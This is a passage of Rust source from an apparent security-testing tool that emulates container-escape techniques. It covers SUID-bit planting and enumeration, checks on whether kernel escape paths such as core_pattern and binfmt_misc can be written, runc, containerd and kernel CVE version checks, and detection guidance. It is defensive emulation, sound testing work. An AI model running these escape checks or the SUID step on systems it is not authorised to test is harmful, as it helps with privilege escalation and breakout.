                                info!(
                                    "[T1611-SUID] [ESCAPE] SUID binary in shared mount: {}",
                                    test_path
                                );
                            } else {
                                findings.push(format!(
                                    "[EXEC] chmod u+s on {} - BLOCKED",
                                    mount.target
                                ));
                            }
                        }
                    } else {
                        findings.push(format!(
                            "[INFO] Cannot write to shared mount: {}",
                            mount.target
                        ));
                    }
                }
            }

            // =========================================================
            // Additional SUID discovery and manipulation
            // =========================================================

            // 8. Find existing SUID binaries that could be abused
            info!("[T1611-SUID] Executing: find /usr -perm -4000 2>/dev/null | head -20");
            let find_suid = Command::new("bash")
                .args([
                    "-c",
                    "find /usr /bin /sbin -perm -4000 2>/dev/null | head -20",
                ])
                .output()
                .await;

            if let Ok(output) = find_suid {
                if output.status.success() {
                    let stdout = String::from_utf8_lossy(&output.stdout);
                    let suid_count = stdout.lines().count();
                    findings.push(format!(
                        "[INFO] Found {} existing SUID binaries",
                        suid_count
                    ));

                    // Log potentially dangerous SUID binaries
                    let dangerous = [
                        "nmap", "vim", "find", "awk", "perl", "python", "ruby", "php", "node",
                    ];
                    for line in stdout.lines() {
                        for d in &dangerous {
                            if line.contains(d) {
                                findings.push(format!(
                                    "[WARNING] Potentially exploitable SUID: {}",
                                    line
                                ));
                                debug!("[T1611-SUID] Dangerous SUID binary: {}", line);
                            }
                        }
                    }

                    let suid_list_file = format!("{}/existing_suid_binaries.txt", output_dir);
                    if let Ok(mut f) = private_file(&suid_list_file) {
                        let _ = f.write_all(output.stdout.as_slice());
                        artefacts.push(suid_list_file);
                    }
                }
            }

            // 9. Check for SGID binaries too
            info!("[T1611-SUID] Executing: find /usr -perm -2000 2>/dev/null | head -10");
            let find_sgid = Command::new("bash")
                .args(["-c", "find /usr /bin -perm -2000 2>/dev/null | head -10"])
                .output()
                .await;

            if let Ok(output) = find_sgid {
                if output.status.success() {
                    let stdout = String::from_utf8_lossy(&output.stdout);
                    let sgid_count = stdout.lines().count();
                    if sgid_count > 0 {
                        findings.push(format!("[INFO] Found {} SGID binaries", sgid_count));
                    }
                }
            }

            // 10. Check mount options for nosuid
            info!("[T1611-SUID] Checking mount options for nosuid restrictions");
            for mount in enumerate_mounts_with_prefix("T1611-SUID").iter() {
                if mount.options.contains("nosuid") {
                    findings.push(format!(
                        "[SAFE] Mount {} has nosuid - SUID escape blocked",
                        mount.target
                    ));
                    debug!("[T1611-SUID] nosuid mount: {}", mount.target);
                } else if mount.target == "/tmp" || mount.target.starts_with("/mnt") {
                    findings.push(format!(
                        "[WARNING] Mount {} allows SUID - potential escape vector",
                        mount.target
                    ));
                }
            }

            // Write findings report
            let report_file = format!("{}/suid_escape_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let report = format!(
                    "SignalBench T1611-SUID - SUID Privilege Escalation Escape Report\n{}\n\nContainer Environment:\n  Is Container: {}\n  Runtime: {:?}\n\nPrerequisites:\n  Running as root: {}\n  Same user namespace as host: {}\n\nFindings:\n{}\n",
                    "=".repeat(60),
                    container_env.is_container,
                    container_env.runtime,
                    is_root,
                    same_userns,
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let escape_possible = is_root && same_userns;
            let message = if escape_possible {
                "SUID privilege escalation escape possible - root in same user namespace as host"
                    .to_string()
            } else if is_root {
                "Running as root but different user namespace - SUID persistence on host uncertain"
                    .to_string()
            } else {
                "SUID escape not feasible - not running as root".to_string()
            };
            let message = host_qualified_verdict(
                detect_container_environment_with_prefix("T1611-SUID").is_container,
                message,
            );

            info!("[T1611-SUID] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!(
                "[T1611-SUID] Starting cleanup of {} artefacts",
                artefacts.len()
            );

            // Remove SUID bits before deletion for safety
            for artefact in artefacts.iter().filter(|a| a.contains("signalbench_suid") && is_own_file(a)) {
                debug!("[T1611-SUID] Removing SUID bit from: {}", artefact);
                let _ = Command::new("chmod").args(["u-s", artefact]).output().await;
            }
            remove_artifacts(artefacts)
                .map_err(|e| format!("[T1611-SUID] Cleanup incomplete: {e}"))?;

            info!("[T1611-SUID] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611-BREAKOUT: Advanced Container Breakout Vectors
// =============================================================================
// Implements additional breakout techniques from LinPEAS and deepce:
// - core_pattern: /proc/sys/kernel/core_pattern userspace handler hijacking
// - binfmt_misc: Binary format handler exploitation
// - uevent_helper: Kernel uevent helper exploitation
// - release_agent improvements with better detection

pub struct AdvancedContainerBreakout {}

/// T1611-BREAKOUT's verdict: each kernel setting that can be written is a
/// way out.
fn breakout_verdict(findings: &[String]) -> String {
    match findings.iter().filter(|f| f.starts_with("[VULN]")).count() {
        0 => "Advanced breakout: No direct escape vectors available".to_string(),
        n => format!("Advanced breakout: {n} escape vectors detected!"),
    }
}

#[async_trait]
impl AttackTechnique for AdvancedContainerBreakout {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611-BREAKOUT".to_string(),
            name: "Advanced Container Breakout Vectors".to_string(),
            description: "READ-ONLY container breakout analysis testing multiple kernel \
                escape vectors from LinPEAS and deepce. Reads and analyses core_pattern \
                configuration (/proc/sys/kernel/core_pattern), binfmt_misc handler status \
                (/proc/sys/fs/binfmt_misc), uevent_helper settings (/sys/kernel/uevent_helper), \
                and kernel modprobe/hotplug paths. Uses permission checks via stat() and access() to \
                detect writability without modification. Safe for security assessment - no system \
                changes made."
                .to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for output files".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_breakout".to_string()),
                },
                TechniqueParameter {
                    name: "test_core_pattern".to_string(),
                    description: "Analyse core_pattern configuration".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "test_binfmt".to_string(),
                    description: "Analyse binfmt_misc handlers".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "test_uevent".to_string(),
                    description: "Analyse uevent_helper settings".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for: reads of /proc/sys/kernel/core_pattern, access to \
                /proc/sys/fs/binfmt_misc directory listing, reads of /sys/kernel/uevent_helper, \
                CAP_SYS_ADMIN capability checks, sysctl queries for kernel parameters, \
                stat() calls on kernel tunable paths."
                .to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["root".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_breakout".to_string());

            let test_core_pattern = config
                .parameters
                .get("test_core_pattern")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            let test_binfmt = config
                .parameters
                .get("test_binfmt")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            let test_uevent = config
                .parameters
                .get("test_uevent")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            debug!("[T1611-BREAKOUT] Starting Advanced Container Breakout technique");
            debug!("[T1611-BREAKOUT] Output directory: {}", output_dir);
            debug!(
                "[T1611-BREAKOUT] Tests: core_pattern={}, binfmt={}, uevent={}",
                test_core_pattern, test_binfmt, test_uevent
            );

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();

            // Detect container environment
            let container_env = detect_container_environment_with_prefix("T1611-BREAKOUT");
            debug!(
                "[T1611-BREAKOUT] Container: is_container={}, runtime={:?}",
                container_env.is_container, container_env.runtime
            );

            // Parse capabilities
            let caps = parse_capabilities_with_prefix("T1611-BREAKOUT");
            let has_sys_admin = has_capability(&caps, CAP_SYS_ADMIN);
            debug!("[T1611-BREAKOUT] CAP_SYS_ADMIN: {}", has_sys_admin);

            // Check if root
            let is_root = unsafe { libc::geteuid() } == 0;
            debug!("[T1611-BREAKOUT] Running as root: {}", is_root);

            if dry_run {
                info!("[DRY RUN] Would perform Advanced Container Breakout:");
                info!("[DRY RUN] - Check for CAP_SYS_ADMIN capability");
                if test_core_pattern {
                    info!("[DRY RUN] - Read and analyse /proc/sys/kernel/core_pattern");
                    info!("[DRY RUN] - Check whether core_pattern can be written (read-only)");
                }
                if test_binfmt {
                    info!("[DRY RUN] - Enumerate /proc/sys/fs/binfmt_misc");
                    info!("[DRY RUN] - Check whether a binary handler can be registered (read-only)");
                }
                if test_uevent {
                    info!("[DRY RUN] - Read /sys/kernel/uevent_helper");
                    info!("[DRY RUN] - Check whether uevent_helper can be written (read-only)");
                }
                info!("[DRY RUN] - Write findings to: {}", output_dir);

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform advanced container breakout tests".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Create output directory
            debug!("[T1611-BREAKOUT] Creating output directory: {}", output_dir);
            let output_dir = private_output_dir("[T1611-BREAKOUT]", &output_dir)?;
            artefacts.push(output_dir.clone());

            findings.push(format!(
                "[INFO] Container detected: {}",
                container_env.is_container
            ));
            findings.push(format!(
                "[INFO] Container runtime: {:?}",
                container_env.runtime
            ));
            findings.push(format!("[INFO] Running as root: {}", is_root));
            findings.push(format!("[INFO] CAP_SYS_ADMIN: {}", has_sys_admin));

            // =========================================================
            // 1. Core Pattern Analysis (READ-ONLY)
            // =========================================================
            if test_core_pattern {
                info!("[T1611-BREAKOUT] Analysing core_pattern escape vector (read-only)");

                // Read current core_pattern
                let core_pattern_path = "/proc/sys/kernel/core_pattern";
                info!("[T1611-BREAKOUT] Reading: {}", core_pattern_path);

                match fs::read_to_string(core_pattern_path) {
                    Ok(current) => {
                        let current = current.trim();
                        findings.push(format!("[INFO] Current core_pattern: {}", current));
                        debug!("[T1611-BREAKOUT] Current core_pattern: {}", current);

                        // Check if it starts with | (userspace handler)
                        if current.starts_with('|') {
                            findings.push("[WARNING] core_pattern uses userspace handler - potentially exploitable".to_string());
                        } else if current.contains('/') {
                            findings.push("[INFO] core_pattern uses file path - core dumps written to filesystem".to_string());
                        }

                        // Check write permissions via stat (read-only check)
                        let metadata = fs::metadata(core_pattern_path);
                        match metadata {
                            Ok(m) => {
                                use std::os::unix::fs::PermissionsExt;
                                let mode = m.permissions().mode();
                                let writable = can_write(core_pattern_path);
                                findings.push(format!(
                                    "[INFO] core_pattern permissions: {:o} (writable: {})",
                                    mode & 0o777,
                                    writable
                                ));

                                if writable {
                                    findings.push("[VULN] core_pattern is writable with current privileges".to_string());
                                }
                            }
                            Err(e) => {
                                findings.push(format!("[INFO] Cannot stat core_pattern: {}", e));
                            }
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[INFO] core_pattern read - inaccessible: {}", e));
                    }
                }

                // Read via sysctl command (read-only)
                info!("[T1611-BREAKOUT] Executing: sysctl kernel.core_pattern");
                let sysctl_output = Command::new("sysctl")
                    .args(["kernel.core_pattern"])
                    .output()
                    .await;

                if let Ok(output) = sysctl_output {
                    if output.status.success() {
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        findings.push(format!(
                            "[EXEC] sysctl kernel.core_pattern: {}",
                            stdout.trim()
                        ));
                    }
                }
            }

            // =========================================================
            // 2. binfmt_misc Analysis (READ-ONLY)
            // =========================================================
            if test_binfmt {
                info!("[T1611-BREAKOUT] Analysing binfmt_misc escape vector (read-only)");

                let binfmt_path = "/proc/sys/fs/binfmt_misc";
                let binfmt_register = format!("{}/register", binfmt_path);
                let binfmt_status = format!("{}/status", binfmt_path);

                // Check if binfmt_misc is mounted
                if Path::new(binfmt_path).exists() {
                    findings.push(format!("[INFO] binfmt_misc mounted at: {}", binfmt_path));

                    // Read status (read-only)
                    info!("[T1611-BREAKOUT] Reading: {}", binfmt_status);
                    if let Ok(status) = fs::read_to_string(&binfmt_status) {
                        findings.push(format!("[INFO] binfmt_misc status: {}", status.trim()));
                    }

                    // Check register file permissions (read-only stat check)
                    if Path::new(&binfmt_register).exists() {
                        let metadata = fs::metadata(&binfmt_register);
                        match metadata {
                            Ok(m) => {
                                use std::os::unix::fs::PermissionsExt;
                                let mode = m.permissions().mode();
                                let writable = can_write(&binfmt_register);
                                findings.push(format!(
                                    "[INFO] binfmt_misc register permissions: {:o} (writable: {})",
                                    mode & 0o777,
                                    writable
                                ));

                                if writable {
                                    findings.push("[VULN] binfmt_misc register is writable - handler injection possible".to_string());
                                }
                            }
                            Err(e) => {
                                findings.push(format!(
                                    "[INFO] Cannot stat binfmt_misc register: {}",
                                    e
                                ));
                            }
                        }
                    }

                    // List existing handlers (read-only)
                    info!("[T1611-BREAKOUT] Executing: ls -la {}", binfmt_path);
                    let ls_output = Command::new("ls").args(["-la", binfmt_path]).output().await;

                    if let Ok(output) = ls_output {
                        if output.status.success() {
                            let stdout = String::from_utf8_lossy(&output.stdout);
                            let handler_count = stdout.lines().count().saturating_sub(3);
                            findings.push(format!(
                                "[INFO] binfmt_misc handlers: {} registered",
                                handler_count
                            ));

                            // Log handlers found
                            for line in stdout.lines().skip(3) {
                                if !line.contains("register") && !line.contains("status") {
                                    findings.push(format!(
                                        "[INFO] Handler: {}",
                                        line.split_whitespace().last().unwrap_or("unknown")
                                    ));
                                }
                            }
                        }
                    }
                } else {
                    findings.push(
                        "[INFO] binfmt_misc not mounted - technique not applicable".to_string(),
                    );
                }
            }

            // =========================================================
            // 3. uevent_helper Analysis (READ-ONLY)
            // =========================================================
            if test_uevent {
                info!("[T1611-BREAKOUT] Analysing uevent_helper escape vector (read-only)");

                let uevent_path = "/sys/kernel/uevent_helper";

                // Read current uevent_helper (read-only)
                info!("[T1611-BREAKOUT] Reading: {}", uevent_path);
                match fs::read_to_string(uevent_path) {
                    Ok(current) => {
                        let current = current.trim();
                        findings.push(format!("[INFO] Current uevent_helper: '{}'", current));

                        if !current.is_empty() {
                            findings.push("[WARNING] uevent_helper is set - device hotplug has custom handler".to_string());
                        }

                        // Check write permissions via stat (read-only)
                        let metadata = fs::metadata(uevent_path);
                        match metadata {
                            Ok(m) => {
                                use std::os::unix::fs::PermissionsExt;
                                let mode = m.permissions().mode();
                                let writable = can_write(uevent_path);
                                findings.push(format!(
                                    "[INFO] uevent_helper permissions: {:o} (writable: {})",
                                    mode & 0o777,
                                    writable
                                ));

                                if writable {
                                    findings.push("[VULN] uevent_helper is writable - hotplug hijacking possible".to_string());
                                }
                            }
                            Err(e) => {
                                findings.push(format!("[INFO] Cannot stat uevent_helper: {}", e));
                            }
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[INFO] uevent_helper read - inaccessible: {}", e));
                    }
                }
            }

            // =========================================================
            // 4. Additional Kernel Escape Vectors (READ-ONLY)
            // =========================================================
            info!("[T1611-BREAKOUT] Checking additional kernel escape vectors (read-only)");

            // Read modprobe path (read-only)
            let modprobe_path = "/proc/sys/kernel/modprobe";
            if let Ok(modprobe) = fs::read_to_string(modprobe_path) {
                findings.push(format!("[INFO] kernel.modprobe: {}", modprobe.trim()));

                // Check permissions (read-only)
                if can_write(modprobe_path) {
                    findings.push(
                        "[VULN] kernel.modprobe is writable - module hijacking possible".to_string(),
                    );
                }
            }

            // Read hotplug helper (read-only)
            let hotplug_path = "/proc/sys/kernel/hotplug";
            if let Ok(hotplug) = fs::read_to_string(hotplug_path) {
                findings.push(format!("[INFO] kernel.hotplug: {}", hotplug.trim()));
            }

            // Read sysrq (read-only)
            let sysrq_path = "/proc/sys/kernel/sysrq";
            if let Ok(sysrq) = fs::read_to_string(sysrq_path) {
                findings.push(format!("[INFO] kernel.sysrq: {}", sysrq.trim()));
            }

            // Write report
            let report_file = format!("{}/breakout_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let report = format!(
                    "SignalBench T1611-BREAKOUT - Advanced Container Breakout Report\n{}\n\nEnvironment:\n  Container: {}\n  Runtime: {:?}\n  Root: {}\n  CAP_SYS_ADMIN: {}\n\nFindings:\n{}\n",
                    "=".repeat(60),
                    container_env.is_container,
                    container_env.runtime,
                    is_root,
                    has_sys_admin,
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let message = breakout_verdict(&findings);
            let message = host_qualified_verdict(
                detect_container_environment_with_prefix("T1611-BREAKOUT").is_container,
                message,
            );

            info!("[T1611-BREAKOUT] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!(
                "[T1611-BREAKOUT] Starting cleanup of {} artefacts",
                artefacts.len()
            );

            remove_artifacts(artefacts)
                .map_err(|e| format!("[T1611-BREAKOUT] Cleanup incomplete: {e}"))?;

            info!("[T1611-BREAKOUT] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611-CVE: Runtime CVE Vulnerability Check
// =============================================================================
// Checks container runtime versions for known CVEs:
// - CVE-2019-5736 (runc < 1.0.0-rc6)
// - CVE-2020-15257 (containerd < 1.3.9, 1.4.x < 1.4.3)
// - CVE-2022-0847 (Dirty Pipe - kernel 5.8 to 5.16.11)
// - CVE-2016-5195 (Dirty COW - kernel < 4.8.3)

pub struct RuntimeCveCheck {}

/// Whether `runc --version`'s output is that of a runc with CVE-2019-5736
/// (fixed in 1.0.0-rc6; None: no version in it).  Only the first line is
/// runc's own: the ones below it are the spec's ("1.0.2-dev") and Go's.
fn runc_cve_2019_5736(output: &str) -> Option<bool> {
    let version = output.lines().next()?.strip_prefix("runc version ")?.split_whitespace().next()?;
    let (numbers, suffix) = version.split_once(['-', '+', '~']).unwrap_or((version, ""));
    let mut parts = numbers.split('.').map(|n| n.parse::<u32>());
    let major = parts.next()?.ok()?;
    let minor = parts.next().and_then(Result::ok).unwrap_or(0);
    let patch = parts.next().and_then(Result::ok).unwrap_or(0);
    // "rc5", "rc5+dev", "rc.1"
    let candidate = suffix.strip_prefix("rc").and_then(|rc| {
        let digits: String =
            rc.trim_start_matches('.').chars().take_while(char::is_ascii_digit).collect();
        digits.parse::<u32>().ok()
    });
    Some(major == 0 || ((major, minor, patch) == (1, 0, 0) && candidate.is_some_and(|rc| rc < 6)))
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum KernelCve {
    Vulnerable,
    /// In the affected range by its number, which a distribution (and the
    /// old longterm series) does not change when it takes the fix.
    CannotTell,
    NotAffected,
}

/// Whether kernel `release` (uname -r) has Dirty Pipe (CVE-2022-0847) and
/// Dirty COW (CVE-2016-5195), as far as its number says; None when it is no
/// kernel's version.
fn kernel_cves(release: &str) -> Option<(KernelCve, KernelCve)> {
    let numbers = release.split(['-', '+', '_']).next()?;
    let mut parts = numbers.split('.').map(|n| {
        n.chars().take_while(char::is_ascii_digit).collect::<String>().parse::<u32>()
    });
    let major = parts.next()?.ok()?;
    let minor = parts.next()?.ok()?;
    let patch = parts.next().and_then(Result::ok).unwrap_or(0);
    // A kernel.org build is "5.15.24", with at most an -rc; "-91-generic",
    // "-162.el9.x86_64", "-amd64" are distributions'.
    let suffix = &release[numbers.len()..];
    let distribution = patch == 0
        || !(suffix.is_empty() || suffix.starts_with("-rc"))
        || major == 3
        || (major, minor) == (4, 1);
    let verdict = |affected: bool| match (affected, distribution) {
        (false, _) => KernelCve::NotAffected,
        (true, true) => KernelCve::CannotTell,
        (true, false) => KernelCve::Vulnerable,
    };
    // Dirty Pipe came with 5.8; fixed in 5.10.102, 5.15.25 and 5.16.11.
    let dirty_pipe = major == 5
        && match minor {
            10 => patch < 102,
            15 => patch < 25,
            16 => patch < 11,
            _ => (8..16).contains(&minor),
        };
    // Dirty COW: fixed in 4.8.3, 4.7.9 and 4.4.26.
    let dirty_cow = major < 4
        || (major == 4
            && match minor {
                4 => patch < 26,
                7 => patch < 9,
                8 => patch < 3,
                _ => minor < 8,
            });
    Some((verdict(dirty_pipe), verdict(dirty_cow)))
}

#[async_trait]
impl AttackTechnique for RuntimeCveCheck {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611-CVE".to_string(),
            name: "Runtime CVE Vulnerability Check".to_string(),
            description: "Detects vulnerable container runtime and kernel versions that enable \
                container escape. Checks runc for CVE-2019-5736 (proc/self/exe overwrite), \
                containerd for CVE-2020-15257 (abstract socket hijacking), and kernel versions \
                for Dirty Pipe (CVE-2022-0847) and Dirty COW (CVE-2016-5195). Based on Traitor \
                and LinPEAS vulnerability detection patterns."
                .to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![TechniqueParameter {
                name: "output_dir".to_string(),
                description: "Directory for output files".to_string(),
                required: false,
                default: Some("/tmp/signalbench_cve".to_string()),
            }],
            detection: "Monitor for: version queries to container runtimes (runc --version, \
                containerd --version), kernel version enumeration (uname -r), reading \
                /proc/version, CVE-related reconnaissance patterns."
                .to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_cve".to_string());

            debug!("[T1611-CVE] Starting Runtime CVE Vulnerability Check");
            debug!("[T1611-CVE] Output directory: {}", output_dir);

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();
            let mut vulnerabilities = Vec::new();

            if dry_run {
                info!("[DRY RUN] Would perform Runtime CVE Vulnerability Check:");
                info!("[DRY RUN] - Execute: runc --version");
                info!("[DRY RUN] - Execute: containerd --version");
                info!("[DRY RUN] - Execute: docker version");
                info!("[DRY RUN] - Execute: uname -r");
                info!("[DRY RUN] - Read: /proc/version");
                info!("[DRY RUN] - Check for CVE-2019-5736 (runc)");
                info!("[DRY RUN] - Check for CVE-2020-15257 (containerd)");
                info!("[DRY RUN] - Check for CVE-2022-0847 (Dirty Pipe)");
                info!("[DRY RUN] - Check for CVE-2016-5195 (Dirty COW)");

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform runtime CVE checks".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Create output directory
            let output_dir = private_output_dir("[T1611-CVE]", &output_dir)?;
            artefacts.push(output_dir.clone());

            // =========================================================
            // 1. Check runc version for CVE-2019-5736
            // =========================================================
            info!("[T1611-CVE] Checking runc version");

            let runc_paths = [
                "runc",
                "/usr/bin/runc",
                "/usr/sbin/runc",
                "/usr/local/bin/runc",
            ];
            let mut runc_version: Option<String> = None;

            for runc_path in &runc_paths {
                debug!("[T1611-CVE] Trying: {} --version", runc_path);
                // By its path it is not one PATH was checked for: a group
                // may write to /usr/local/bin, and root would run its runc.
                if runc_path.starts_with('/') {
                    if let Err(e) = trusted_program(Path::new(runc_path)) {
                        if Path::new(runc_path).exists() {
                            findings.push(format!("[INFO] {runc_path} not run: {e}"));
                        }
                        continue;
                    }
                }
                let output = Command::new(runc_path).args(["--version"]).output().await;

                if let Ok(out) = output {
                    if out.status.success() {
                        let version_str = String::from_utf8_lossy(&out.stdout);
                        findings.push(format!(
                            "[INFO] runc version: {}",
                            version_str.lines().next().unwrap_or("")
                        ));
                        runc_version = Some(version_str.to_string());

                        match runc_cve_2019_5736(&version_str) {
                            Some(true) => {
                                vulnerabilities.push("CVE-2019-5736".to_string());
                                findings.push("[VULNERABLE] CVE-2019-5736: runc < 1.0.0-rc6 - container escape via /proc/self/exe".to_string());
                            }
                            Some(false) => findings.push(
                                "[SAFE] runc version appears patched for CVE-2019-5736".to_string(),
                            ),
                            None => findings.push("[INFO] runc's version could not be read".to_string()),
                        }
                        break;
                    }
                }
            }

            if runc_version.is_none() {
                findings.push("[INFO] runc not found or not accessible".to_string());
            }

            // =========================================================
            // 2. Check containerd version for CVE-2020-15257
            // =========================================================
            info!("[T1611-CVE] Checking containerd version");

            let containerd_output = Command::new("containerd")
                .args(["--version"])
                .output()
                .await;

            if let Ok(output) = containerd_output {
                if output.status.success() {
                    let version_str = String::from_utf8_lossy(&output.stdout);
                    findings.push(format!("[INFO] containerd: {}", version_str.trim()));

                    // Parse version for CVE-2020-15257
                    // Vulnerable: < 1.3.9 or 1.4.x < 1.4.3
                    let version_line = version_str.lines().next().unwrap_or("");
                    if let Some(ver_part) = version_line.split_whitespace().find(|s| {
                        s.starts_with("v")
                            || s.chars()
                                .next()
                                .map(|c| c.is_ascii_digit())
                                .unwrap_or(false)
                    }) {
                        let ver = ver_part.trim_start_matches('v');
                        let parts: Vec<&str> = ver.split('.').collect();

                        if parts.len() >= 2 {
                            let major = parts[0].parse::<u32>().unwrap_or(0);
                            let minor = parts[1].parse::<u32>().unwrap_or(0);
                            let patch = parts
                                .get(2)
                                .and_then(|p| {
                                    p.chars()
                                        .take_while(|c| c.is_ascii_digit())
                                        .collect::<String>()
                                        .parse::<u32>()
                                        .ok()
                                })
                                .unwrap_or(0);

                            let is_vulnerable = (major == 1 && minor == 3 && patch < 9)
                                || (major == 1 && minor == 4 && patch < 3)
                                || (major == 1 && minor < 3)
                                || (major == 0);

                            if is_vulnerable {
                                vulnerabilities.push("CVE-2020-15257".to_string());
                                findings.push("[VULNERABLE] CVE-2020-15257: containerd < 1.3.9/1.4.3 - abstract socket escape".to_string());
                            } else {
                                findings.push(
                                    "[SAFE] containerd version appears patched for CVE-2020-15257"
                                        .to_string(),
                                );
                            }
                        }
                    }
                }
            } else {
                findings.push("[INFO] containerd not found or not accessible".to_string());
            }

            // =========================================================
            // 3. Check kernel version for Dirty Pipe and Dirty COW
            // =========================================================
            info!("[T1611-CVE] Checking kernel version");

            let uname_output = Command::new("uname").args(["-r"]).output().await;

            if let Ok(output) = uname_output {
                if output.status.success() {
                    let kernel_version = String::from_utf8_lossy(&output.stdout).trim().to_string();
                    findings.push(format!("[INFO] Kernel version: {}", kernel_version));
                    debug!("[T1611-CVE] Kernel: {}", kernel_version);

                    if let Some((dirty_pipe, dirty_cow)) = kernel_cves(&kernel_version) {
                        for (cve, state, affected) in [
                            ("CVE-2022-0847 (Dirty Pipe)", dirty_pipe, "5.8 to 5.16.10 - arbitrary file overwrite"),
                            ("CVE-2016-5195 (Dirty COW)", dirty_cow, "before 4.8.3 - copy-on-write race condition"),
                        ] {
                            findings.push(match state {
                                KernelCve::Vulnerable => {
                                    vulnerabilities.push(cve[..cve.find(' ').unwrap_or(cve.len())].to_string());
                                    format!("[VULNERABLE] {cve}: kernel {kernel_version} is unfixed ({affected})")
                                }
                                KernelCve::CannotTell => format!(
                                    "[INFO] {cve}: kernel {kernel_version} is in the affected range ({affected}); distributions backport the fix without changing the number: check the package's changelog"
                                ),
                                KernelCve::NotAffected => format!("[SAFE] Kernel not vulnerable to {cve}"),
                            });
                        }
                    }
                }
            }

            // Read /proc/version for additional info
            if let Ok(proc_version) = fs::read_to_string("/proc/version") {
                findings.push(format!("[INFO] /proc/version: {}", proc_version.trim()));
            }

            // =========================================================
            // 4. Check Docker version
            // =========================================================
            info!("[T1611-CVE] Checking Docker version");

            let docker_output = Command::new("docker")
                .args(["version", "--format", "{{.Server.Version}}"])
                .output()
                .await;

            if let Ok(output) = docker_output {
                if output.status.success() {
                    let docker_version = String::from_utf8_lossy(&output.stdout).trim().to_string();
                    findings.push(format!("[INFO] Docker version: {}", docker_version));
                }
            }

            // Write report
            let report_file = format!("{}/cve_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let report = format!(
                    "SignalBench T1611-CVE - Runtime CVE Vulnerability Report\n{}\n\nVulnerabilities Found: {}\n{}\n\nDetailed Findings:\n{}\n",
                    "=".repeat(60),
                    vulnerabilities.len(),
                    if vulnerabilities.is_empty() { "None".to_string() } else { vulnerabilities.join(", ") },
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let message = if vulnerabilities.is_empty() {
                "No known runtime CVE vulnerabilities detected".to_string()
            } else {
                format!(
                    "VULNERABLE: {} CVEs detected - {}",
                    vulnerabilities.len(),
                    vulnerabilities.join(", ")
                )
            };

            info!("[T1611-CVE] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!("[T1611-CVE] Starting cleanup");

            remove_artifacts(artefacts)
                .map_err(|e| format!("[T1611-CVE] Cleanup incomplete: {e}"))?;

            info!("[T1611-CVE] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611-NS: Namespace Escape Detection
// =============================================================================

pub struct NamespaceEscapeDetection {}

#[async_trait]
impl AttackTechnique for NamespaceEscapeDetection {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611-NS".to_string(),
            name: "Namespace Escape Detection".to_string(),
            description: "Detects namespace isolation weaknesses that enable container escape. \
                Compares container namespaces with PID 1 (init) to identify shared namespaces. \
                When namespaces are shared (especially pid, mnt, or net), the container may \
                have direct access to host resources. Based on deepce and LinPEAS namespace \
                enumeration patterns."
                .to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![TechniqueParameter {
                name: "output_dir".to_string(),
                description: "Directory for output files".to_string(),
                required: false,
